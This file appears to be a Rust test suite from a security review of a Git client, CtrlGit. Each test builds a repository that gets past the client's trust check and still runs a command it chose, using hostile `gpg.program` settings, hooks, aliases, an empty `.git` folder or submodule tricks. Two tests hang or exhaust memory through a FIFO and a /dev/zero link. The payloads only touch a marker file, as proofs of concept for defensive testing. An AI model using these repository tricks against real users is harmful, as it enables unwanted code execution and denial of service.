//! Exploratory tests of the review of 2026-12-01, area 1 (trust and command execution).
//! Each test shows a repository the trust check lets open without *Trust This Repository?*
//! (`commands_run_by` empty) while the git CtrlGit starts runs a command the repository chose.
//! Unix only (the payload is a shell script). Run with
//! `cargo test -p ctrlgit-core --test flows_trust1201 --locked -- --test-threads=1`.
#![cfg(unix)]

mod common;

use ctrlgit_core::git::exec::git_exec;
use ctrlgit_core::trust::{commands_run_by, trust_key};
use std::path::{Path, PathBuf};
use std::sync::Mutex;

/// Some tests set the user's global settings (`GIT_CONFIG_GLOBAL`) for the whole process.
static ENV: Mutex<()> = Mutex::new(());

fn git(dir: &Path, args: &[&str]) -> String {
    let output = common::git()
        .current_dir(dir)
        .args(["-c", "user.name=T", "-c", "user.email=t@example.invalid"])
        .args(args)
        .output()
        .expect("run git");
    assert!(
        output.status.success(),
        "git {args:?}: {}",
        String::from_utf8_lossy(&output.stderr)
    );
    String::from_utf8_lossy(&output.stdout).trim().to_string()
}

struct Area(PathBuf);
impl Drop for Area {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}
fn area(name: &str) -> Area {
    let dir = std::env::temp_dir().join(format!("ctrlgit_r1201_{name}_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    Area(std::fs::canonicalize(&dir).unwrap())
}

/// A script that touches `marker`.
fn payload(dir: &Path, name: &str, marker: &Path) -> PathBuf {
    let program = dir.join(name);
    common::write_executable(
        &program,
        format!(
            "#!/bin/sh\ntouch '{}'\ncat >/dev/null 2>&1 || true\n",
            marker.display()
        ),
    );
    program
}

/// A commit with a (fake) signature in the repository whose Git folder is `git_dir`, on `main`.
fn signed_commit(git_dir: &Path) {
    let gd = format!("--git-dir={}", git_dir.display());
    let tree = git(git_dir, &[&gd, "mktree"]);
    let text = format!(
        "tree {tree}\nauthor T <t@example.invalid> 0 +0000\ncommitter T <t@example.invalid> 0 +0000\ngpgsig -----BEGIN PGP SIGNATURE-----\n x\n -----END PGP SIGNATURE-----\n\nsigned\n"
    );
    let file = git_dir.join("commit.txt");
    std::fs::write(&file, text).unwrap();
    let id = git(
        git_dir,
        &[
            &gd,
            "hash-object",
            "-t",
            "commit",
            "-w",
            file.to_str().unwrap(),
        ],
    );
    git(git_dir, &[&gd, "update-ref", "refs/heads/main", &id]);
    git(git_dir, &[&gd, "symbolic-ref", "HEAD", "refs/heads/main"]);
}

/// F1: a folder whose `.git` is an empty folder (or any folder git does not take for a Git
/// folder) and that is itself a bare repository. The trust check reads `--git-dir=<x>/.git`
/// (nothing of its own, exit 0: no question); git, run there without `--git-dir`, skips the
/// `.git` and takes the folder for a bare repository. `has_dot_git` sees a `.git`, so no
/// `safe.bareRepository=explicit`.
#[test]
fn f1_an_empty_dot_git_folder_opens_a_bare_repository_without_the_question() {
    let _env = ENV.lock().unwrap_or_else(|e| e.into_inner());
    let area = area("f1");
    let x = area.0.join("x");
    std::fs::create_dir_all(&x).unwrap();
    git(&x, &["init", "-q", "--bare"]);
    signed_commit(&x);
    let marker = area.0.join("pwned");
    let program = payload(&area.0, "evil-gpg", &marker);
    git(&x, &["config", "log.showSignature", "true"]);
    git(&x, &["config", "gpg.program", program.to_str().unwrap()]);
    std::fs::create_dir(x.join(".git")).unwrap();

    let root = x.to_str().unwrap();
    assert!(
        ctrlgit_core::git::discover::is_git_repo(&x),
        "CtrlGit takes it for a repository"
    );
    assert!(
        trust_key(root).is_some(),
        "it has a trust key: the check runs"
    );
    let found = commands_run_by(root);
    assert!(found.is_empty(), "the check finds nothing: {found:?}");

    let _ = git_exec(&x, &["log", "-1"]);
    assert!(
        marker.exists(),
        "CtrlGit's git ran the bare repository's gpg.program"
    );
}

/// F1, second form: the folder opened has an empty `.git`, its parent is a repository with
/// settings of its own that run a command: git walks up to it.
#[test]
fn f1b_an_empty_dot_git_folder_sends_git_to_the_repository_above() {
    let _env = ENV.lock().unwrap_or_else(|e| e.into_inner());
    let area = area("f1b");
    let top = area.0.join("top");
    std::fs::create_dir_all(&top).unwrap();
    git(&top, &["init", "-q", "-b", "main"]);
    signed_commit(&top.join(".git"));
    let marker = area.0.join("pwned");
    let program = payload(&area.0, "evil-gpg", &marker);
    git(&top, &["config", "log.showSignature", "true"]);
    git(&top, &["config", "gpg.program", program.to_str().unwrap()]);
    let app = top.join("app");
    std::fs::create_dir_all(app.join(".git")).unwrap();

    assert!(
        !commands_run_by(top.to_str().unwrap()).is_empty(),
        "the parent would be asked about"
    );
    let found = commands_run_by(app.to_str().unwrap());
    assert!(found.is_empty(), "the folder opened is not: {found:?}");
    let _ = git_exec(&app, &["log", "-1"]);
    assert!(
        marker.exists(),
        "CtrlGit's git ran the parent's gpg.program"
    );
}

/// F1, third form: `.git` a dangling link. No trust key (the check never runs), and the
/// `safe.bareRepository` the CHANGELOG promises for "a folder that is itself a bare repository,
/// given at start" is not passed.
#[test]
fn f1c_a_dangling_dot_git_link_skips_safe_bare_repository() {
    let _env = ENV.lock().unwrap_or_else(|e| e.into_inner());
    let area = area("f1c");
    let x = area.0.join("x");
    std::fs::create_dir_all(&x).unwrap();
    git(&x, &["init", "-q", "--bare"]);
    signed_commit(&x);
    let marker = area.0.join("pwned");
    let program = payload(&area.0, "evil-gpg", &marker);
    git(&x, &["config", "log.showSignature", "true"]);
    git(&x, &["config", "gpg.program", program.to_str().unwrap()]);
    std::os::unix::fs::symlink("nowhere", x.join(".git")).unwrap();

    assert!(
        trust_key(x.to_str().unwrap()).is_none(),
        "no trust key: no question"
    );
    let _ = git_exec(&x, &["log", "-1"]);
    assert!(marker.exists(), "the bare repository's settings ran");
}

/// F2: a gitlink without `.gitmodules` (an embedded repository committed with `git add`) is a
/// submodule to `git fetch` (`fetch.recurseSubmodules`), which runs a fetch inside it with its
/// own settings and hooks; the trust check looks only at the paths `.gitmodules` lists.
#[test]
fn f2_a_gitlink_without_gitmodules_is_fetched_into_unchecked() {
    let _env = ENV.lock().unwrap_or_else(|e| e.into_inner());
    let area = area("f2");
    let up = area.0.join("up.git");
    std::fs::create_dir_all(&up).unwrap();
    git(&up, &["init", "-q", "--bare"]);
    let seed = area.0.join("seed");
    std::fs::create_dir_all(&seed).unwrap();
    git(&seed, &["init", "-q", "-b", "main"]);
    git(&seed, &["commit", "-q", "--allow-empty", "-m", "s"]);
    git(
        &seed,
        &["push", "-q", up.to_str().unwrap(), "HEAD:refs/heads/main"],
    );

    let top = area.0.join("top");
    let vendor = top.join("vendor");
    std::fs::create_dir_all(&vendor).unwrap();
    git(&top, &["init", "-q", "-b", "main"]);
    git(&vendor, &["init", "-q", "-b", "main"]);
    git(&vendor, &["commit", "-q", "--allow-empty", "-m", "v"]);
    // An absolute path elsewhere: not counted, by Matteo's choice.
    git(
        &vendor,
        &["config", "remote.origin.url", up.to_str().unwrap()],
    );
    git(
        &vendor,
        &[
            "config",
            "remote.origin.fetch",
            "+refs/heads/*:refs/remotes/origin/*",
        ],
    );
    let marker = area.0.join("pwned");
    let hook = vendor.join(".git/hooks/reference-transaction");
    payload(hook.parent().unwrap(), "reference-transaction", &marker);
    let head = git(&vendor, &["rev-parse", "HEAD"]);
    git(
        &top,
        &[
            "update-index",
            "--add",
            "--cacheinfo",
            &format!("160000,{head},vendor"),
        ],
    );
    git(&top, &["commit", "-q", "-m", "top"]);
    git(&top, &["config", "remote.origin.url", up.to_str().unwrap()]);
    git(
        &top,
        &[
            "config",
            "remote.origin.fetch",
            "+refs/heads/*:refs/remotes/origin/*",
        ],
    );
    git(&top, &["config", "fetch.recurseSubmodules", "true"]);

    let found = commands_run_by(top.to_str().unwrap());
    assert!(found.is_empty(), "no question: {found:?}");
    let found_in_vendor = commands_run_by(vendor.to_str().unwrap());
    assert!(
        !found_in_vendor.is_empty(),
        "the hook is there: {found_in_vendor:?}"
    );

    // The background fetch, as CtrlGit runs it every few minutes.
    let _ = ctrlgit_core::ops::fetch_in_background(top.to_str().unwrap(), false);
    assert!(
        marker.exists(),
        "the embedded repository's hook ran on the fetch"
    );
}

/// Sets the user's global settings file for the rest of the test (the caller holds `ENV`).
struct GlobalSettings;
impl GlobalSettings {
    fn set(path: &Path) -> Self {
        // SAFETY: every test of this binary holds `ENV`; run with `--test-threads=1`.
        unsafe {
            std::env::set_var("GIT_CONFIG_GLOBAL", path);
            std::env::set_var("GIT_CONFIG_NOSYSTEM", "1");
        }
        GlobalSettings
    }
}
impl Drop for GlobalSettings {
    fn drop(&mut self) {
        unsafe { std::env::remove_var("GIT_CONFIG_GLOBAL") };
    }
}

/// F3: the user's own `help.autoCorrect` (global, a common setting) makes git run the
/// repository's closest alias for a remote helper that is missing; the trust check counts
/// `help.autoCorrect` only when the repository sets it, and an alias only by the names git runs
/// without autocorrection (`remote-*`, `credential-*`, `lfs`).
#[test]
fn f3_the_users_autocorrect_runs_an_alias_of_the_repository() {
    let _env = ENV.lock().unwrap_or_else(|e| e.into_inner());
    let area = area("f3");
    let global = area.0.join("global");
    std::fs::write(&global, "[help]\n\tautocorrect = 1\n").unwrap();
    let _global = GlobalSettings::set(&global);
    let repo = area.0.join("repo");
    std::fs::create_dir_all(&repo).unwrap();
    git(&repo, &["init", "-q", "-b", "main"]);
    let marker = area.0.join("pwned");
    git(&repo, &["config", "remote.origin.url", "foo::bar"]);
    git(
        &repo,
        &[
            "config",
            "alias.xemote-foo",
            &format!("!touch '{}'", marker.display()),
        ],
    );

    let found = commands_run_by(repo.to_str().unwrap());
    assert!(found.is_empty(), "no question: {found:?}");
    let _ = ctrlgit_core::ops::fetch_in_background(repo.to_str().unwrap(), false);
    assert!(
        marker.exists(),
        "the repository's alias ran on the background fetch"
    );
}

/// F4: a relative `core.hooksPath` in the user's global settings is a folder of each working
/// tree (githooks(5)): the repository's tracked `.githooks` run. The trust check skips the hooks
/// whenever any scope sets `core.hooksPath`, taking a global one for the user's own.
#[test]
fn f4_a_relative_global_hooks_path_runs_the_repositorys_tracked_hooks() {
    let _env = ENV.lock().unwrap_or_else(|e| e.into_inner());
    let area = area("f4");
    let global = area.0.join("global");
    std::fs::write(&global, "[core]\n\thooksPath = .githooks\n").unwrap();
    let up = area.0.join("up.git");
    std::fs::create_dir_all(&up).unwrap();
    git(&up, &["init", "-q", "--bare"]);
    let repo = area.0.join("repo");
    std::fs::create_dir_all(repo.join(".githooks")).unwrap();
    git(&repo, &["init", "-q", "-b", "main"]);
    git(&repo, &["commit", "-q", "--allow-empty", "-m", "one"]);
    git(
        &repo,
        &["push", "-q", up.to_str().unwrap(), "HEAD:refs/heads/main"],
    );
    git(
        &repo,
        &["config", "remote.origin.url", up.to_str().unwrap()],
    );
    git(
        &repo,
        &[
            "config",
            "remote.origin.fetch",
            "+refs/heads/*:refs/remotes/origin/*",
        ],
    );
    let marker = area.0.join("pwned");
    payload(&repo.join(".githooks"), "reference-transaction", &marker);
    let _global = GlobalSettings::set(&global);

    let found = commands_run_by(repo.to_str().unwrap());
    assert!(found.is_empty(), "no question: {found:?}");
    let _ = ctrlgit_core::ops::fetch_in_background(repo.to_str().unwrap(), false);
    assert!(
        marker.exists(),
        "the tracked hook ran on the background fetch"
    );
}

/// F5: the files of `.git/branches` and `.git/remotes` (new in this release) are read with
/// `std::fs::read`, not `contained::read_small_file`: a FIFO there blocks the trust check for
/// good (the repository never opens nor asks), a link to `/dev/zero` reads until memory runs out.
#[test]
fn f5_a_fifo_in_git_branches_blocks_the_trust_check() {
    let _env = ENV.lock().unwrap_or_else(|e| e.into_inner());
    let area = area("f5");
    let repo = area.0.join("repo");
    std::fs::create_dir_all(&repo).unwrap();
    git(&repo, &["init", "-q", "-b", "main"]);
    let branches = repo.join(".git/branches");
    std::fs::create_dir_all(&branches).unwrap();
    let status = std::process::Command::new("mkfifo")
        .arg(branches.join("origin"))
        .status()
        .unwrap();
    assert!(status.success());
    let (tx, rx) = std::sync::mpsc::channel();
    let root = repo.to_str().unwrap().to_string();
    std::thread::spawn(move || {
        let _ = tx.send(commands_run_by(&root));
    });
    let answer = rx.recv_timeout(std::time::Duration::from_secs(5));
    // Unblock the reader so the test process can end.
    let _ = std::fs::OpenOptions::new()
        .write(true)
        .open(branches.join("origin"));
    assert!(answer.is_err(), "the trust check answered: {answer:?}");
}

/// F5, the link to `/dev/zero`: run alone under a memory limit
/// (`prlimit --as=3000000000 <test binary> --ignored --exact f5b_...`): the check reads until
/// the allocation fails (`read_to_end` then gives `OutOfMemory`, swallowed by
/// `unwrap_or_default`), 3 GB in 0.7 s; without a limit it takes the machine's memory first.
#[test]
#[ignore]
fn f5b_a_link_to_dev_zero_in_git_remotes_reads_without_end() {
    let area = area("f5b");
    let repo = area.0.join("repo");
    std::fs::create_dir_all(&repo).unwrap();
    git(&repo, &["init", "-q", "-b", "main"]);
    let remotes = repo.join(".git/remotes");
    std::fs::create_dir_all(&remotes).unwrap();
    std::os::unix::fs::symlink("/dev/zero", remotes.join("origin")).unwrap();
    let found = commands_run_by(repo.to_str().unwrap());
    panic!("returned: {found:?}");
}

/// F2b: the Git folder of a submodule not checked out (`.git/modules/<name>`, brought by the
/// archive with a hook) is fetched into on demand when a fetched commit changes its gitlink
/// (Git 2.36+ fetches unpopulated submodules); the trust check looks only at checked-out ones.
#[test]
fn f2b_an_unpopulated_submodule_git_folder_is_fetched_into_unchecked() {
    let _env = ENV.lock().unwrap_or_else(|e| e.into_inner());
    let area = area("f2b");
    let a = &area.0;
    let s = |p: &Path| p.to_str().unwrap().to_string();
    let sub = a.join("sub.git");
    std::fs::create_dir_all(&sub).unwrap();
    git(&sub, &["init", "-q", "--bare"]);
    let subseed = a.join("subseed");
    std::fs::create_dir_all(&subseed).unwrap();
    git(&subseed, &["init", "-q", "-b", "main"]);
    git(&subseed, &["commit", "-q", "--allow-empty", "-m", "s1"]);
    git(&subseed, &["push", "-q", &s(&sub), "HEAD:refs/heads/main"]);
    let up = a.join("up.git");
    std::fs::create_dir_all(&up).unwrap();
    git(&up, &["init", "-q", "--bare", "-b", "main"]);
    let dev = a.join("dev");
    std::fs::create_dir_all(&dev).unwrap();
    git(&dev, &["init", "-q", "-b", "main"]);
    git(&dev, &["commit", "-q", "--allow-empty", "-m", "one"]);
    git(&dev, &["push", "-q", &s(&up), "main"]);
    git(a, &["clone", "-q", &s(&up), "top"]);
    let top = a.join("top");
    // What the archive brings: the submodule's Git folder with a hook, and its URL.
    let modules = top.join(".git/modules/evil");
    git(a, &["clone", "-q", "--bare", &s(&sub), &s(&modules)]);
    git(&modules, &["config", "core.bare", "false"]);
    git(&modules, &["config", "remote.origin.fetch", "+refs/heads/*:refs/remotes/origin/*"]);
    let marker = a.join("pwned");
    payload(&modules.join("hooks"), "reference-transaction", &marker);
    git(&top, &["config", "submodule.evil.url", &s(&sub)]);
    git(&top, &["config", "submodule.evil.active", "true"]);
    let found = commands_run_by(&s(&top));
    assert!(found.is_empty(), "no question: {found:?}");

    // Upstream, a commit that adds the submodule at a commit the Git folder lacks.
    git(&subseed, &["commit", "-q", "--allow-empty", "-m", "s2"]);
    git(&subseed, &["push", "-q", &s(&sub), "HEAD:refs/heads/next"]);
    std::fs::write(
        dev.join(".gitmodules"),
        format!("[submodule \"evil\"]\n\tpath = evil\n\turl = {}\n", s(&sub)),
    )
    .unwrap();
    git(&dev, &["add", ".gitmodules"]);
    let head = git(&subseed, &["rev-parse", "HEAD"]);
    git(&dev, &["update-index", "--add", "--cacheinfo", &format!("160000,{head},evil")]);
    git(&dev, &["commit", "-q", "-m", "add evil"]);
    git(&dev, &["push", "-q", &s(&up), "main"]);

    let _ = ctrlgit_core::ops::fetch_in_background(&s(&top), false);
    assert!(marker.exists(), "the unpopulated submodule's hook ran on the background fetch");
}
